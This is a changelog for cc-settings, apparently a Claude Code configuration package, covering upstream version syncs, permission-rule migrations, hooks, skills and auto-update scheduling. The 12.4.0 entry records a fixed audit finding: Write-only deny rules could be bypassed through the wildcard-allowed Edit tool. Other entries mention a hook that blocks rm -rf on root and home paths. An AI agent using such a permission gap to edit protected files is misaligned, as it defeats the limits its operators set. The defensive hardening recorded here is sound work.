- `src/codemap/tools.ts` is the new single registry behind both the MCP server's `tools/list`/`tools/call` and the CLI verb dispatch (N8) — previously two hand-maintained definitions of the same surface. Codemap also gains its missing tests: `getArch`/`getTree`/`getCalls`/`getChangeImpact` coverage plus a JSON-RPC protocol test (`tests/codemap-mcp.test.ts`).

**Consolidated (behavior-identical):**
- `ReviewQueueStateSchema` hoisted from `statusline.ts` into `src/lib/review-queue.ts`; all readers/writers (`tool-cadence.ts`, `session-start.ts`, `review-batch.ts`) now zod-validate instead of casting (N2), matching the repo's stated state-file policy.
- `pruneArtifacts()` added to `artifact-store.ts`; the three hand-rolled mtime-prune loops in `checkpoint.ts`, `handoff.ts`, `session-start.ts` now call it (N6).
- `intEnv` exported (plus new `parseIntArg`) from `hook-config.ts`; six NaN-guard parse copies replaced (N11).
- `emitAdditionalContext()` added to `hook-runtime.ts`; four hooks' identical inline emits replaced (N13).
- `handoff.ts`'s PreCompact git reads parallelized via `Promise.all`, mirroring `checkpoint.ts` (N14).
- One shared `SHELL_SEGMENT_SEP_RE` in `hook-command.ts` replaces the twin separator regexes in `audit-hooks.ts` / `safety-net.ts` (N15).
- Generic `formatLintFindings()`/`hasLintErrors()` in `lint-frontmatter.ts` replace five copy-pasted formatter pairs; the five per-module severity unions are now aliases of `LintSeverity` (N7).
- `lint-knowledge.ts` imports `NON_NOTE_FILES` from `knowledge-index.ts` instead of redeclaring it (N12); `inProjectSourceFiles` deduped into `codemap/program.ts` (N16).

**Dependencies:**
- `@biomejs/biome` 2.5.0 → 2.5.4 (N17).
- `typescript` stays at 6.0.3: the audit's N3 recommendation (upgrade to 7.x) is **blocked** — TS 7's Go-native package drops the v6 JS compiler API that `src/codemap/` consumes (`ts.isArrowFunction`, `ts.SourceFile`, …). The audit report has been corrected; revisit if codemap adopts the TS 7 API or pins the API package separately.

## [12.4.1] — 2026-07-20

Upstream sync with Claude Code v2.1.215 (from v2.1.211; 2.1.213 was never released). Reference-surface only — four new env vars and one new built-in tool tracked; no behavior change to shipped config.

**Adopted:**
- `CLAUDE_CODE_MAX_WEB_SEARCHES_PER_SESSION` env var (2.1.212, session-wide WebSearch cap, default 200) in manifest + docs env table.
- `CLAUDE_CODE_MAX_SUBAGENTS_PER_SESSION` env var (2.1.212, per-session subagent-spawn cap, default 200, `/clear` resets) in manifest + docs env table — worth knowing about given cc-settings' fan-out-heavy delegation defaults.
- `CLAUDE_CODE_MCP_AUTO_BACKGROUND_MS` env var (2.1.212, MCP calls over the threshold auto-background, default 2 min, `0` disables) in manifest + docs env table.
- `CLAUDE_CODE_OTEL_CONTENT_MAX_LENGTH` env var (2.1.214, OTel content-attribute truncation limit, default 60 KB) in manifest + docs env table.
- `EndConversation` tool (2.1.214) in manifest `knownBuiltinTools`.

**Skipped:** the rest of 2.1.212–2.1.215 has no cc-settings contract surface. Notably: the single-segment `dir/**` rule-scoping fix (2.1.214) doesn't affect shipped config — no single-segment globs in `config/30-permissions.json`, and all hook `if:` conditions are `Bash(...)` forms; `subagentStatusLine` effort payload (2.1.214) — cc-settings doesn't wire a subagent statusline; SessionStart `"fork"` source (2.1.214) — `session-start.ts` doesn't branch on source; `/verify` + `/code-review` no longer auto-run natively (2.1.215) — reduces collision risk with the cc-settings `/verify` skill.

**Files changed:**
- upstream/claude-code-manifest.json
- docs/settings-reference.md
- src/setup.ts
- .claude-plugin/plugin.json
- CHANGELOG.md

## [12.4.0] — 2026-07-16

Upstream sync with Claude Code v2.1.211 (from v2.1.205). Headline: migrated the shipped permission rules off the newly deprecated `Write(path)`/`Glob(path)`/`NotebookEdit(path)` forms before they start warning at every session start.

**Adopted:**
- Migrated `config/30-permissions.json` off `Write(path)`/`NotebookEdit(path)`/`Glob(path)` permission rules, which trigger a startup warning as of 2.1.210 (`Edit(path)`/`Read(path)` rules now govern those tools). Allow list: dropped `Write(*)`, `Glob(*)`, `NotebookEdit(*)` — already covered by `Edit(*)` and `Read(*)`. Deny list: converted the eight `Write(~/...)` rules to `Edit(~/...)` equivalents (deduped against the two pre-existing `Edit` denies). This also closes audit finding M22 (Write-only deny rules were bypassable via the wildcard-allowed Edit tool).
- Added the migrated rules to `DEPRECATED_PERMISSION_PATTERNS` in `src/lib/settings-merge.ts` so existing installs prune the stale forms on next sync instead of keeping them alive as "user extras". Exact-match patterns only — user-authored `Write(...)` rules are left untouched.
- `axScreenReader` setting (2.1.208, screen-reader plain-text rendering) in `src/schemas/settings.ts`, manifest, and docs; env counterpart `CLAUDE_AX_SCREEN_READER` in manifest + docs env table.
- `vimInsertModeRemaps` setting (2.1.208, two-key insert-mode sequences → `<Esc>` in vim mode) in `src/schemas/settings.ts`, manifest, and docs.
- `CLAUDE_CODE_PROCESS_WRAPPER` env var (2.1.208, corporate launcher wrapper for self-spawns) in manifest + docs env table.
- `CLAUDE_CODE_FORWARD_SUBAGENT_TEXT` env var (2.1.211, include subagent text/thinking in `stream-json` output; pairs with `--forward-subagent-text`) in manifest + docs env table.
- `request_timeout_ms` per-server field in `src/schemas/mcp.ts` (`mcpCommon`) — 2.1.206 fixed it being ignored for `--mcp-config`/`.mcp.json` servers.

**Skipped:** the rest of 2.1.206–2.1.211 is bug fixes and TUI polish with no cc-settings contract surface (auto-mode availability on Bedrock/Vertex/Foundry was already covered by the existing `disableAutoMode` key; plugin `${user_config.*}` shell-form rejection — cc-settings hooks already use exec form).

**Files changed:**
- config/30-permissions.json
- src/lib/settings-merge.ts
- src/schemas/settings.ts
- src/schemas/mcp.ts, schemas/settings.schema.json, schemas/claude-json.schema.json
- upstream/claude-code-manifest.json
- docs/settings-reference.md
- src/setup.ts
- CHANGELOG.md

## [12.3.1] — 2026-07-14

Restart-pending banner now actually clears when you restart a resumed session.

**Fixed:**
- The `⟳ v<X> installed — restart Claude to apply` statusline banner keyed its "what version did this session start on" record to the session id, written only on the session's first-ever render. Claude Code keeps the same session id across a resume, so a resumed conversation stayed pinned to the version it saw days ago and the banner never cleared — no matter how many restarts. `session-start.ts` (which fires on every launch AND resume) now refreshes that record to the currently installed version, making the banner process-scoped as intended: restart + resume clears it; an update landing mid-session still shows it.
- Shared `refreshSessionInstallMap()` helper in `src/lib/version-delta.ts` replaces the statusline's inline map-prune logic (statusline keeps a first-render fallback write).
- The statusline rendered entirely gray under Claude Code: `lib/colors.ts` gates every ANSI code on `process.stdout.isTTY`, and Claude Code captures the statusline through a pipe, so the whole palette resolved to empty strings (only emoji glyphs showed color). The statusline now uses its own ungated palette (same brand values, `NO_COLOR` still honored) — branch name, dirty marker, rate-limit %, review queue, drift badge, and restart banner all render in color.

**Files changed:**
- src/lib/version-delta.ts
- src/scripts/session-start.ts
- src/hooks/statusline.ts
- tests/version-drift.test.ts

## [12.3.0] — 2026-07-10

Built-in daily auto-update: cc-settings can now keep itself current without anyone running `/cc` by hand.

**Adopted:**
- `setup.sh` can register a macOS `launchd` job (`src/lib/schedule.ts`) that runs daily at 10:00 local time: pulls the cc-settings repo, re-runs the installer non-interactively, and sends a desktop notification on success/failure. Skips itself (and notifies) on an uncommitted checkout; no auto-rollback on failure — human-in-the-loop, matching the rest of the security posture.
- Opt-in, ask-once-remember-forever enrollment (`decideAutoUpdate()`): a non-interactive run (CI, or the nightly job re-running `setup.sh` itself) can never silently enroll or unenroll anyone — the decision only ever changes from a real TTY prompt or an explicit `--auto-update=on|off` flag. Locked in by an exhaustive table test over every flag/sentinel/TTY combination (`tests/schedule.test.ts`).
- Statusline `⟳ v<X> installed — restart Claude to apply` banner for sessions started before an update landed.
- `--status` now reports auto-update enrollment, whether the launchd plist is present, and the last nightly run's outcome.
- New SECURITY.md section documenting the launchd job as a persistence surface outside the four existing defense layers — the plist itself is unmonitored, but what it executes (`auto-update.ts`) is covered by the content manifest.

**Files changed:**
- src/lib/schedule.ts
- src/scripts/auto-update.ts
- src/lib/prompts.ts
- src/scripts/notify.ts
- src/lib/version-delta.ts
- src/setup.ts
- src/lib/status.ts
- src/lib/status-types.ts
- src/lib/install-display.ts
- src/lib/install-cmds.ts
- src/hooks/statusline.ts
- tests/schedule.test.ts
- tests/auto-update-script.test.ts
- tests/install-e2e.test.ts
- tests/setup-args.test.ts
- tests/version-drift.test.ts
- tests/status.test.ts
- SECURITY.md
- MANUAL.md

## [12.2.6] — 2026-07-09

MultiEdit retirement: Claude Code removed the MultiEdit tool, and the permission rules still naming it warned `matches no known tool — check for typos` at every session start.

**Adopted:**
- Removed all `MultiEdit(...)` permission rules from `config/30-permissions.json` (1 allow, 2 deny) and dropped `MultiEdit` from the `config/40-hooks.json` freeze-guard matcher, `agents/{implementer,maestro}.md` tools lists, and `skills/lighthouse` allowed-tools.
- New `DEPRECATED_PERMISSION_PATTERNS` prune in the settings merger — the permissions counterpart of the hooks `DEPRECATED_COMMAND_PATTERNS` (PR #51). Without it, the union merge preserves removed rules forever as "user extras" on every existing install; with it, the next sync deletes them and reports `Pruned N stale permission rule(s) naming removed tools`.
- Cross-model review round (Codex, gpt-5.6-sol) hardened the prune: deprecated rules are now filtered from BOTH inputs (a rule present in team+user, or team-only via the `alwaysAccept` deny path, previously survived), `additionalDirectories` is exempted (paths, not rules — a directory literally named `MultiEdit(...)` must not be deleted), and a post-prune-empty array now merges to `[]` instead of leaking the raw deprecated array through the strategy's object spread. Also swept the remaining stale MultiEdit mentions out of the freeze skill/hook comments, tool-cadence's file-edit map, frontmatter/hooks/settings references, and SECURITY.md.
- Zero-warning hygiene pass: fixed the `log-bash.test.ts` timezone flake (`bun test` pins the runner to UTC while the spawned logger inherited the host zone, so date-stamped filenames disagreed for a few hours a day near UTC midnight — the test now pins the child to UTC and derives filenames from the same `ymd()` the logger uses), cleared all standing Biome warnings (dead `CryptoHasher` import in engine-pin, `$schema` literal keys in light-profile, template/non-null-assertion style in fingerprint tests, misplaced suppression in audit-hooks tests), and ran `biome migrate` for the deprecated `rules.recommended` config field.

**Files changed:**
- config/30-permissions.json
- config/40-hooks.json
- agents/implementer.md
- agents/maestro.md
- skills/lighthouse/SKILL.md
- skills/freeze/SKILL.md
- src/lib/settings-merge.ts
- src/lib/freeze.ts
- src/hooks/freeze-guard.ts
- src/hooks/tool-cadence.ts
- src/scripts/freeze.ts
- tests/settings-merge.test.ts
- tests/log-bash.test.ts
- tests/audit-hooks.test.ts
- tests/hooks-fingerprint.test.ts
- src/lib/engine-pin.ts
- src/lib/light-profile.ts
- biome.json
- docs/settings-reference.md
- docs/frontmatter-reference.md
- docs/hooks-reference.md
- SECURITY.md
- src/setup.ts
- .claude-plugin/plugin.json
- CHANGELOG.md

## [12.2.5] — 2026-07-09

Laws pass: named the mental models behind three existing rules, from the team's curated laws list (clementroche/laws). No behavior changes — the rules existed; now they say why.

**Adopted:**
- AGENTS.md Laziness Ladder names its rationale: the ladder is a Jevons Paradox countermeasure — cheap code generation grows code volume and maintenance debt unless deletion is the default.
- CLAUDE-FULL.md briefing contract names the failure mode: thin subagent prompts are the curse of knowledge in action (you assume shared context; the subagent has none).
- skills/nuclear-review/references/audit-contract.md §3 names why disprove-first and the rejected ledger exist: Brandolini's law (refutation costs 10x production, so the burden of proof sits on the finder) and survivorship bias (survivor-only reports hide what was cleared).

Considered and skipped: Moore's, Wirth's (subsumed by Jevons here), Dunning–Kruger (CONFIRMED/PLAUSIBLE already is the countermeasure), Halo, Prisoner's Dilemma, Streisand, Paris Syndrome — no enforcement mapping; decoration is context spend.

**Files changed:**
- AGENTS.md
- CLAUDE-FULL.md
- skills/nuclear-review/references/audit-contract.md
- src/setup.ts
- .claude-plugin/plugin.json
- CHANGELOG.md

## [12.2.4] — 2026-07-09

Ponytail-alignment pass: one missing ladder rung, one trigger collision, one prose-duplication landmine.

**Adopted:**
- AGENTS.md Laziness Ladder gains rung 2 — "Does this codebase already do it? — reuse it; extend before you re-create" — the one rung of the ponytail decision ladder the standard was missing, and the one the consolidation findings below violate.
- `strategist` no longer claims "should we even build this?" — that trigger phrase was listed verbatim in both `strategist` and `plan-ceo-review`, leaving the skill selector unable to disambiguate. It now belongs to `plan-ceo-review` alone.
- `plan-ceo-review` cross-references its siblings instead of silently re-deriving them: Step 0 points open-ended product conversations to `/strategist`; Section 2 names itself as `/oracle` risks mode applied per-plan.
- `review` now escalates: auth/payments/crypto/input-validation/breaking-API diffs get an explicit pointer to `/verify` (previously the escalation existed only if the user knew to ask).
- Shared audit plumbing extracted to `skills/nuclear-review/references/audit-contract.md`: the Codex cross-model pass, team-knowledge reconciliation (reclassify-never-suppress invariant), and the finding contract (stable IDs, CONFIRMED/PLAUSIBLE, disprove-first, considered-&-rejected ledger). `nuclear-review` Phases 2b/2c and `adversarial-audit`'s shared-contract section now reference it instead of restating ~40 lines each — future contract edits land in one file.

**Deletions / Native-now-redundant:** none upstream; ~55 lines of duplicated contract prose deleted across the two audit skills.

**Files changed:**
- AGENTS.md
- skills/strategist/SKILL.md
- skills/plan-ceo-review/SKILL.md
- skills/review/SKILL.md
- skills/nuclear-review/SKILL.md
- skills/nuclear-review/references/audit-contract.md
- skills/adversarial-audit/SKILL.md
- src/setup.ts
- .claude-plugin/plugin.json
- CHANGELOG.md

## [12.2.3] — 2026-07-09

Upstream sync with Claude Code v2.1.205 (fixes-only release) plus workflow features from the July 2026 session-archive audit.

**Adopted:**
- Manifest bump to v2.1.205. The release is 23 bullets of bug fixes and native-only behaviors (transcript-tamper block, `/doctor` full checkup, background-agent status fixes) — no schema, config, or docs surface in cc-settings tracks any of them. Why this matters: an accurate manifest keeps `bun run upstream:scan` quiet so real drift stands out.
- **Autonomy Contract** in `CLAUDE-FULL.md`: low-stakes agent actions (dep bumps that pass checks, post-merge branch cleanup, CI fixes on approved PRs, doc-only commits) are pre-approved — act and report, don't ask. Hard always-ask line for anything outside the darkroomengineering org. Why this matters: a session-archive audit found ~150 pure-approval turns that changed no outcomes.
- **Voice** section in `CLAUDE-FULL.md`: the ghostwriting voice rule (plain, no em dashes, effect over mechanism) stated once instead of re-specified per session.
- **Ship land mode** (`skills/ship/SKILL.md`): existing PR → fix CI → merge → clean branches local+remote → report. The back half ship never had.
- **New `triage` skill**: first-pass sweep of client/unfamiliar repos with a hard read-only guardrail on external-org repos (never commit/push/PR).

**Deletions / Native-now-redundant:** none. Checked v2.1.205's "auto mode asks before `rm -rf` on unresolved variables" against `src/hooks/safety-net.ts` — complementary, not overlapping: safety-net hard-blocks literal root/home/cwd targets in all modes; upstream prompts on unresolved vars in auto mode only.

**Files changed:**
- upstream/claude-code-manifest.json
- CLAUDE-FULL.md
- skills/ship/SKILL.md
- skills/triage/SKILL.md
- src/lib/managed-skills.ts
- src/setup.ts
- .claude-plugin/plugin.json
- CHANGELOG.md

## [12.2.2] — 2026-07-08

Upstream sync with Claude Code v2.1.204 (from v2.1.202). Both upstream versions are bug-fixes-only — background-agent/daemon reliability, TUI polish, and a headless SessionStart hook-streaming fix — so no schema or config changes; this release is manifest/docs tracking only.

**Adopted:**
- `CLAUDE_CODE_DISABLE_MOUSE` env var added to the manifest `knownEnvVars` and the `docs/settings-reference.md` env table. The v2.1.203 fix for attached background sessions ignoring it revealed this full mouse-capture opt-out (companion to `CLAUDE_CODE_DISABLE_MOUSE_CLICKS`, v2.1.195) was never tracked. Why this matters: the env table is the reference users grep when a TUI toggle misbehaves — an untracked opt-out is invisible.
- Manifest housekeeping: `advisorModel` added to `knownSettingsKeys`. PR #126 added it to `src/schemas/settings.ts` but never updated the manifest, so `bun run upstream:scan` flagged a false-positive settings-key drift on every run. Why this matters: a scanner that always warns trains people to ignore it.

**Deletions / Native-now-redundant:** none. Checked the v2.1.203 permission-mode footer badge against `src/hooks/statusline.ts` — the statusline doesn't render permission mode, so no overlap.

**Files changed:**
- upstream/claude-code-manifest.json
- docs/settings-reference.md
- src/setup.ts
- .claude-plugin/plugin.json
- CHANGELOG.md

## [12.2.1] — 2026-07-07

Correction: the Fable 5 promo did **not** end July 7 — Anthropic [extended it](https://support.claude.com/en/articles/15424964-claude-fable-5-promotional-access) to **2026-07-12 11:59 PM PT** (up to 50% of the weekly limit on `fable`, shared pool, no extra cost). v12.1.0 reverted the committed default to `opus[1m]` on the July-7 assumption; that revert **stays** — the committed default is deliberately `opus[1m]` so fresh installs never silently spend usage credits, and the merger's user-wins behavior means the repo default never reaches existing installs anyway. The free window is reached the real way: **`/model fable` per session** through July 12. Only the guidance was wrong: `docs/agent-models.md` header and `MANUAL.md` default-model note corrected from "promo ended / credit-gated as of July 7" to "free per-session through July 12, then credit-gated." No config or agent-pin change.

## [12.2.0] — 2026-07-07

Three-part batch: shadcn/improve folds, first real `/harvest` run, and the v2.1.202 upstream sync.

**Harvested from production transcripts** (first live run of the `/harvest` skill, v12.1.0 — evidence: two programa sessions from 2026-07-06, both independently exhibiting the top procedure):

- **Verify subagent claims independently** (`orchestrate`) — a subagent's "done" is a claim: re-run its briefed verification against the real artifact; check its capability envelope (a no-Bash implementer zeroed files instead of deleting them and still reported done); fix-solo vs re-delegate rule for breaks found during verification; SendMessage-resume cut-off agents instead of respawning.
- **When CI goes red** (`ship` Step 9) — reproduce the exact failing guard locally against the real built artifact before re-pushing; canonical bump scripts over hand-edited version fields; never trust a watcher pipeline's exit code — read `.conclusion` explicitly.
- **Blame before blaming** (`fix` Diagnose step) — commits named in a bug report are hypotheses; blame the affected file's history first (the transcript's "regression" predated all three accused commits).

**Sync with Claude Code v2.1.202:** docs-only. `MANUAL.md` `/review` note updated (v2.1.202 reverted native `/review <pr>` to fast single-pass; multi-agent review only via `/code-review <level> <pr#>`); manifest bumped. The new "Dynamic workflow size" `/config` setting is config-state, not a `settings.json` key — nothing for the strict schema to adopt; all other 2.1.202 entries are behavioral fixes with no cc-settings surface.

Folds from reviewing `shadcn/improve` (audit-to-plans skill; same intelligence-plans/cheap-execution philosophy as our quota routing). No new skill adopted — its audit surface is already owned by `/adversarial-audit` + `/nuclear-review` + `/review`, its executor isolation by `isolation: worktree`, its false-positive vetting by disprove-before-reporting. Four mechanics folded instead:

- **Plan stamps + reconcile** (`project`, `orchestrate`) — plans/issues record the commit SHA they were written against; a reconcile pass re-runs done-criteria of completed tasks (a "done" that no longer verifies gets reopened), refreshes drifted file/line refs, and retires obsoleted tasks with a reason. Kills silent plan drift.
- **Expected-output done criteria + escape hatches** (`agents/implementer.md` REQUIRED BRIEFING items 4/6, CLAUDE-FULL briefing contract) — verification commands must state what success looks like (machine-checkable, never "works correctly"); briefings state the conditions to STOP and report back instead of improvising.
- **Untrusted-diff rule** (`review-batch`) — verbatim posture adopted: verify every hunk traces to a step in the task that produced it; reject out-of-scope changes however plausible they look.
- **Considered & rejected ledger** (`adversarial-audit` output §6, `nuclear-review` output format) — disproved candidate findings get recorded with a one-line reason so future audits check the ledger instead of re-litigating.

## [12.1.0] — 2026-07-07

New skill: `harvest` (36 → 37 skills, cap 40) — captures an unusually good workflow (from a stronger or temporary model, a one-off session, or a teammate's transcript) into a durable, reviewed artifact instead of losing it when the session or model access ends. Six phases: identify what's harvestable (repeatable procedure, not raw intelligence — "the model was smarter" is explicitly not harvestable), gather evidence via interview or transcript analysis, extract four components (procedure / failure modes / quality bar / self-tests), route to the smallest artifact that carries it (skill, rule, profile section, AGENTS.md diff, or `/share-learning` note), write it per the target's own conventions, then validate with 2–3 blind trap prompts (autoresearch's blind-run rule; the traps seed a later `/autoresearch` eval set). Hard approval gate before touching shared standards (AGENTS.md, rules/, profiles/), posting team knowledge, or committing. Explicit non-goals: no model-API sampling, no "operating manual" prose output.

Fable promo window closed on schedule: `config/10-core.json` session default reverted `fable` → `opus[1m]` (the revert pre-announced in 11.30.5). `docs/agent-models.md` header and the MANUAL.md default-model note updated to past tense; agent pins were already on the `opus[1m]` steady state and are unchanged.

## [12.0.0] — 2026-07-06

Major cut capping the July 2026 wave: the adversarial audit fully remediated (28 findings across H/M/L severity + 6 open questions + the design-tensions epic, all closed — 12 PRs and 7 direct commits, see 11.31.x history and issues #74–#108), the `adversarial-audit` skill added (11.32.0), and this release's skill-library upgrades from reviewing `dzhng/skills`:

**Folds (six mechanisms, no new skills — library stays at 36/40):**
- `qa` — Fresh-Eyes Gate: an *unprimed* subagent (images + 2x–4x crops only, no thread history or expected answer) is now mandatory before declaring a visual bug fixed; judge "less wrong", not baseline-match. (from screenshot-critique / compare-screenshots)
- `test` — two new Red Flags: batches of tests written against imagined behavior before any run red, and internals-assertions instead of observable behavior at the outermost entry point. (from write-tests)
- `autoresearch` — Blind-run rule (sample agent never sees the checklist, judge never sees the transcript — leaking either teaches to the test) + "state the bar, not a parts list" checklist authoring. (from eval-skills)
- `plan-feature` — discovery interview reframed as a four-quadrant unknowns walk; new Phase 3 "Close" that rewrites a shipped PRD from build-plan into durable rationale, recording divergences from plan. (from explore-unknowns / close-spec)
- `orchestrate` — Maintenance Checkpoints: a phase is a commit checkpoint, not a stopping point; periodic passes prune plan bloat and refresh handoffs before drift accumulates. (from implement-spec)
- `docs/skill-authoring.md` — two new pitfalls: mirroring the code instead of stating principles (the DT5 lesson), and orphan sibling skills without "Pairs with" cross-links. (from write-docs / write-skills)

**Also:** argument-hints added to all eight multi-mode skills (2850437). Not adopted from dzhng/skills: standalone spec skills (overlap `/build`+`/plan-feature`+`/orchestrate`), `claude`/`preview-shots`/`implement-spec-with-codex` (covered natively); `graphics/renderer` flagged for a future `profiles/webgl` pass. Entire release cross-reviewed by Codex (see commit body).

## [11.32.0] — 2026-07-06

New skill: `adversarial-audit` (35 → 36 skills, cap 40) — whole-repo honesty audits in three modes, adapted from the fable audit goal-spec trio (gist `diegomarino/04970a2b8d9cc419de3ba05b9a03db5a`). **Codebase** mode is the spec that produced the July 2026 cc-settings audit (issues #74–#108: 28 findings, all confirmed and fixed); **docs** mode audits documentation as a product (drift vs code, inverted pyramid, sizing, diagram backlog); **process** mode walks documented journeys empirically in throwaway workspaces and maps the real state machine (generalized from the gist's project-specific spec). All modes share the report contract that made the July remediation executable: stable finding IDs, CONFIRMED/PLAUSIBLE status, concrete failure scenarios, disprove-before-reporting, design tensions vs line findings, optional GitHub-issue filing. Includes the gated fail-open Codex cross-model pass and team-knowledge reconciliation (reclassify, never delete), mirroring nuclear-review Phases 2b/2c. The gist's launcher file was not adopted — the skill system already does its job (distribute the spec, have the agent Read it).

Folded into `nuclear-review`: the same three report mechanics (stable IDs, CONFIRMED/PLAUSIBLE, disprove-first) in its Output Format, and a cross-reference to the new sibling in "When to use vs other review skills" — nuclear-review asks "should this code exist?", adversarial-audit asks "does it do what it promises?".

## [11.31.0] — 2026-07-06

Sync with Claude Code v2.1.201 (spans v2.1.198–201). One schema adoption: the new `"manual"` permission mode (v2.1.200). Also documents the background-agent notification types on the `Notification` hook and the v2.1.199 retry env-var semantics.

**Adopted:**
- `"manual"` permission mode (v2.1.200) — upstream renamed the "default" permission mode to "Manual" across the CLI, `--help`, VS Code, and JetBrains; `--permission-mode manual` and `"defaultMode": "manual"` are accepted alongside `default`. Added `"manual"` to the strict `PermissionMode` enum in `src/schemas/permissions.ts` (which `agents/*.md` frontmatter and profiles inherit), `knownPermissionModes` in the manifest, and the mode lists in `docs/frontmatter-reference.md` and `docs/profiles.md`. Without this, a settings.json or agent using the new alias would fail strict parse.
- Background agent notifications (v2.1.198) — sessions in `claude agents` that need input or finish now fire the `Notification` hook with types `agent_needs_input` / `agent_completed`. Added a "Matcher Values for Notification" section to `docs/hooks-reference.md`. cc-settings' async `notify.ts` Notification hook runs with no matcher, so it already picks these up — desktop notifications for background agents work out of the box; no wiring change needed.
- Retry env-var semantics (v2.1.199) — `CLAUDE_CODE_RETRY_WATCHDOG` now raises the default retry count for non-capacity transient errors to 300 and lifts the `15` cap on `CLAUDE_CODE_MAX_RETRIES`. Updated both rows in `docs/settings-reference.md`; both vars were already tracked in the manifest, so no manifest key changes.

**Deletions / Native-now-redundant:**
- None this cycle.

**Triage notes:**
- Claude in Chrome GA, the `/dataviz` native skill, and the Gateway `anthropicAws` upstream provider (v2.1.198) touch product surfaces cc-settings doesn't configure — no settings key, schema, or doc table tracks gateway providers or native skill rosters.
- The built-in Explore agent inheriting the session model (capped at opus) and subagents inheriting extended-thinking config are native behavior improvements; cc-settings' agent frontmatter and delegation docs make no contrary claims, so nothing to update.
- Removal of the `/agents` wizard doesn't affect cc-settings docs — they reference the `agents/*.md` directory workflow, which is exactly what upstream now recommends.
- Background agents auto-committing and opening draft PRs from worktrees, plus the remaining v2.1.198 entries, are bug fixes and UX/runtime tweaks (retry/backoff on transient network errors, task-panel stuck states, agent-teams failure reporting, `/diff` refresh, fullscreen rendering, `.claude/rules/` symlink resolution, plan-mode read-only auto-allow, highlight.js 11) — none touch cc-settings surface. The symlink rules fix benefits `rules/` users natively.
- v2.1.199 is otherwise entirely bug fixes and UX polish (stacked slash-skill loading, SSL fail-fast guidance, partial-stream preservation, subagent error propagation, background-agent daemon stability on Linux/macOS/SSH, hook stderr surfaced on exit 2, config-reset backup, plan-mode browser-tool prompting, automatic 429 backoff for subscribers) — none touch cc-settings schemas, config, hooks, or agent frontmatter.
- v2.1.200's `AskUserQuestion` dialogs no longer auto-continuing is a behavior default toggled via `/config`; the changelog names no settings key, so nothing to track yet. The `disabledMcpServers`/`enabledMcpServers` crash fix and the remaining v2.1.200 entries are background-agent daemon/roster fixes, screen-reader and tmux rendering improvements, and install-script messaging — no cc-settings surface.
- v2.1.201's single entry (Sonnet 5 sessions dropping the mid-conversation system role for harness reminders) is native runtime behavior — nothing to adopt or document.

**Files changed:**
- src/schemas/permissions.ts
- upstream/claude-code-manifest.json
- docs/hooks-reference.md
- docs/settings-reference.md
- docs/frontmatter-reference.md
- docs/profiles.md
- src/setup.ts
- .claude-plugin/plugin.json
- CHANGELOG.md

## [11.30.5] — 2026-07-05

### Temporary default-model swap — Fable 5 promo window (#72)

Fable 5 redeployed 2026-07-01 as a promo-then-credit-gated tier. `config/10-core.json`'s session default (`"model"`) switched `opus[1m]` → `fable` for the promo window (commit `795fa1b`), so fresh installs and re-installs during this window ride Fable at no extra cost. This is a **temporary** swap, not a reversal of the 11.24.0 suspension decision: Fable is scheduled to revert back to `opus[1m]` on **2026-07-07** once the promo window ends and credit-gating kicks in.

- **`config/10-core.json`**: `"model"` `opus[1m]` → `fable` (temporary, reverts 2026-07-07).
- **Docs intentionally unchanged**: README.md, MANUAL.md, and `docs/*.md` continue to state `opus[1m]` as the standing/decision-tier default — the promo swap is a short-lived config value, not a documented default change. Teammates who want Fable for the promo window without waiting on the merger can run `/model fable` per session.

**Files changed:**
- config/10-core.json
- CHANGELOG.md

## [11.30.4] — 2026-07-01

Sync with Claude Code v2.1.197 (spans v2.1.196–197). Tracks one new environment variable in the manifest and docs; no schema, hook, or wiring changes.

**Adopted:**
- `CLAUDE_ENABLE_STREAM_WATCHDOG` (v2.1.196) — added to `upstream/claude-code-manifest.json` `knownEnvVars` and the env table in `docs/settings-reference.md`. The streaming idle watchdog is now **on by default for all providers**: it aborts and retries a response stream that produces no events for 5 minutes. Set `=0` to disable. Distinct from the already-tracked `CLAUDE_CODE_RETRY_WATCHDOG` (retry cap, not stream idleness); relevant to cc-settings' unattended-session and `/loop` guidance. Manifest-tracked only (env vars affecting CC itself are not part of the settings.json zod schema).

**Deletions / Native-now-redundant:**
- None this cycle.

**Triage notes:**
- Claude Sonnet 5 becoming the default model in Claude Code with a native 1M context and promotional $2/$10-per-Mtok pricing through Aug 31 (v2.1.197) is **already reflected** — commit `4c1acff` landed the Sonnet 5 launch across the model docs. The promo pricing is transient (expires 2026-08-31) and deliberately not encoded. cc-settings pins its own default (`opus[1m]`), so the upstream default change has no effect on this install.
- `/code-review` merging five cleanup finders into one (~25% token cut, v2.1.196) touches native command internals; cc-settings documents no finder count, so nothing to update.
- The MCP `list`/`get` hardening (no longer spawns `.mcp.json` servers a repo self-approved via committed `.claude/settings.json`; untrusted workspaces show `⏸ Pending approval`, v2.1.196) is a native security fix that complements — but requires no change to — cc-settings' supply-chain hook defense.
- Remaining v2.1.196 entries are bug fixes and UX/runtime tweaks (background-session/agent resilience, `/deep-research` verifier-status labeling, MCP OAuth scope negotiation, `/context` on Bedrock, PowerShell git exit-1 parity, voice dictation, rewind-menu regression, agents-view navigation, per-frame render) — none touch cc-settings surface.

**Files changed:**
- upstream/claude-code-manifest.json
- docs/settings-reference.md
- src/setup.ts
- .claude-plugin/plugin.json
- CHANGELOG.md

## [11.30.3] — 2026-06-29

Sync with Claude Code v2.1.195 (v2.1.194 shipped with no changelog entries). Tracks one new environment variable in the manifest and docs; no schema, hook, or wiring changes.

**Adopted:**
- `CLAUDE_CODE_DISABLE_MOUSE_CLICKS` (v2.1.195) — added to `upstream/claude-code-manifest.json` `knownEnvVars` and the env table in `docs/settings-reference.md`. Disables mouse click/drag/hover in the fullscreen renderer while keeping wheel scroll — a sibling of the already-tracked `CLAUDE_CODE_DISABLE_ALTERNATE_SCREEN`, useful where mouse capture interferes with native terminal text selection. Manifest-tracked only (env vars affecting CC itself are not part of the settings.json zod schema).

**Deletions / Native-now-redundant:**
- None this cycle.

**Triage notes:**
- The hyphenated hook-matcher exact-match fix (v2.1.195 — matchers like `code-reviewer` / `mcp__brave-search` previously substring-matched, now exact-match) is **verified-safe** for cc-settings: every hook matcher in `config/40-hooks.json` is a non-hyphenated builtin tool name (`Bash`, `Edit`, `Write|Edit`, `Edit|Write|MultiEdit`), and no hyphenated MCP/agent matchers exist in `config/` or `agents/`. Zero impact.
- Remaining entries are voice-dictation fixes (macOS silence on input-device change, spaceless-language auto-submit, Linux SoX detection), plugin-loader fixes (project-settings consent, `/plugin` name mismatch), and background-task/daemon/Remote-session UX and bug fixes — none touch cc-settings surface.

**Files changed:**
- upstream/claude-code-manifest.json
- docs/settings-reference.md
- src/setup.ts
